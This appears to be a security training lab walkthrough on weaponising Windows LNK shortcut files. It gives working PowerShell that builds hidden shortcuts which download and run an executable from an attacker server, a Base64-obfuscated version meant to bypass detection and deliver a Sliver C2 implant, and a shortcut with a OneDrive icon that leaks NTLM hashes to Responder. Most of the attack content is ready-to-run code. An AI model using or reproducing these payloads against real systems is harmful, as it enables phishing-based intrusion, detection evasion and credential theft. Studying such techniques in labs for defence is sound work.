## Lab Overview

In this lab, we will explore how LNK files are used by attackers for initial access and privilege escalation. These malicious shortcut files can be embedded within phishing documents or delivered as attachments.

In today’s lab, you will perform the following:

* Task #1 – Creating an LNK File Downloader

* Task #2 – Obfuscating LNK Payloads Using Base64 Encoding

* Task #3 – Creating an LNK File NTLM Grabber

## Task #1 - Creating an LMK File Downloader

**Step 1 - Create the Malicious LNK File**

1. Create a powershell script named LNKDownloader.ps1 and include the following: 

```
$obj = New-Object -ComObject WScript.Shell
$link = $obj.CreateShortcut("C:\Users\administrator\Desktop\PowerShell.lnk")
$link.WindowStyle = 7
$link.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$link.Arguments = "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://192.168.56.50/Msgbox32.exe','C:\Windows\Temp\msgbox.exe');Start-Process 'C:\Windows\Temp\msgbox.exe'"
$link.Save()
```

**Step 2 - Set Up the Attacker Environment**

On Kali

1. Host the EXE file using a simple HTTP server:

```
cd Public

sudp python3 -m http.server 80
```

**Step 3 - Execute the LNK File**

On your Windows system:

1. Run LNKDownloader.ps1 to create the LNK file.
2. Double-click on PowerShell.lnk.

![image](https://github.com/user-attachments/assets/3cd034bf-b6a9-4a2b-b8a2-4546a0171dbb)

![image](https://github.com/user-attachments/assets/765fc374-61c5-4964-8f74-820dd6fe9327)

![image](https://github.com/user-attachments/assets/4e17e816-4fdb-44a5-b322-5187da50ee1c)

![image](https://github.com/user-attachments/assets/7787e638-6bf8-4273-8e50-b098f67d5d2a)

## Task 2 – Obfuscating LNK Payloads Using Base64 Encoding

Obfuscating scripts in Base64 format can help bypass detection. In this task, we will encode our payload and execute it via an LNK file. We will also use our implant.exe that we generated using Sliver C2 in our previous labs. The LNK file will act as a first stage downloader for our implant.

**Step 1: Generate the Base64-Encoded PowerShell Payload**

1. Create a new PowerShell script named genEncodedDownloader.ps1:

```
$payload = "(New-Object System.Net.WebClient).DownloadFile('http://192.168.56.50/implant.exe','C:\Windows\Temp\implant.exe');Start-Process 'C:\Windows\Temp\implant.exe'"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($payload)
$encoded = [Convert]::ToBase64String($bytes)
Write-Output $encoded  # Copy this into the .lnk file
```
2. Run this script and copy the bas64 payload

**Step 2: Create the LNK File with Base64 Payload**

1. Modify LNKDownloader2.ps1 to use the encoded payload:

```
$obj = New-Object -ComObject WScript.Shell
$link = $obj.CreateShortcut("C:\Users\administrator\Desktop\ObfuscatedPowerShell.lnk")
$link.WindowStyle = 7
$link.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$link.Arguments = "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -EncodedCommand <BASE64_STRING_HERE>"
$link.Save()
```

2. Replace the '<BASE64_STRING_HERE>' with your payload that you copied earlier

3. Run script and it will create a new powershell icon that links to somewhere else... 

**Step 3: Set Up the Attacker Environment**

1. Start up your sliver C2 using the implant we generated from our previous class

```
sliver-server

multiplayer

mtls
```
2. Host your implant on local python server 

**Step 4: Execute**

1. Run the 'ObfuscatedPowershell.lnk' by clicking on the new powershell icon

2. You should now have generated a new Sliver C2 Session 

3. Go ahead and use that session

```
sliver> use <session-id>
```

4. Run some commands to verify

## Task 3 – Creating an LNK File NTLM Grabber

Attackers can also use LNK files to force authentication and grab NTLM hashes.

**Step 1: Create the NTLM LNK File Generator**

1. Create a PowerShell script named lnk-ntlm.ps1:

```
$obj = New-object -comobject wscript.shell
$link = $obj.createshortcut("C:\Users\administrator\Desktop\ntlm.lnk")
$link.targetpath = "\\192.168.56.50\NTLM.docx"
$link.windowstyle = "1"
$link.IconLocation = "C:\Windows\SysWOW64\OneDrive.ico"
$link.Description = "NTLM Lnk File"
$link.save()
```

2. Running this script will create a shortcut (ntlm.lnk) with the OneDrive icon

**Step 2: Capture NTLM Hashes**

1. On Kali system - start responder to capture NTLM hashses:

```
sudo responder -I eth1 #192.168.56.x network
```

2. On Windows execure lnk-ntlm.ps1 then click on mtlm.lnk

3. This will expose your current logged on user hashes to the attacking machine: 

![image](https://github.com/user-attachments/assets/8a9b3ac9-2880-42a7-8f60-208a4b76be75)

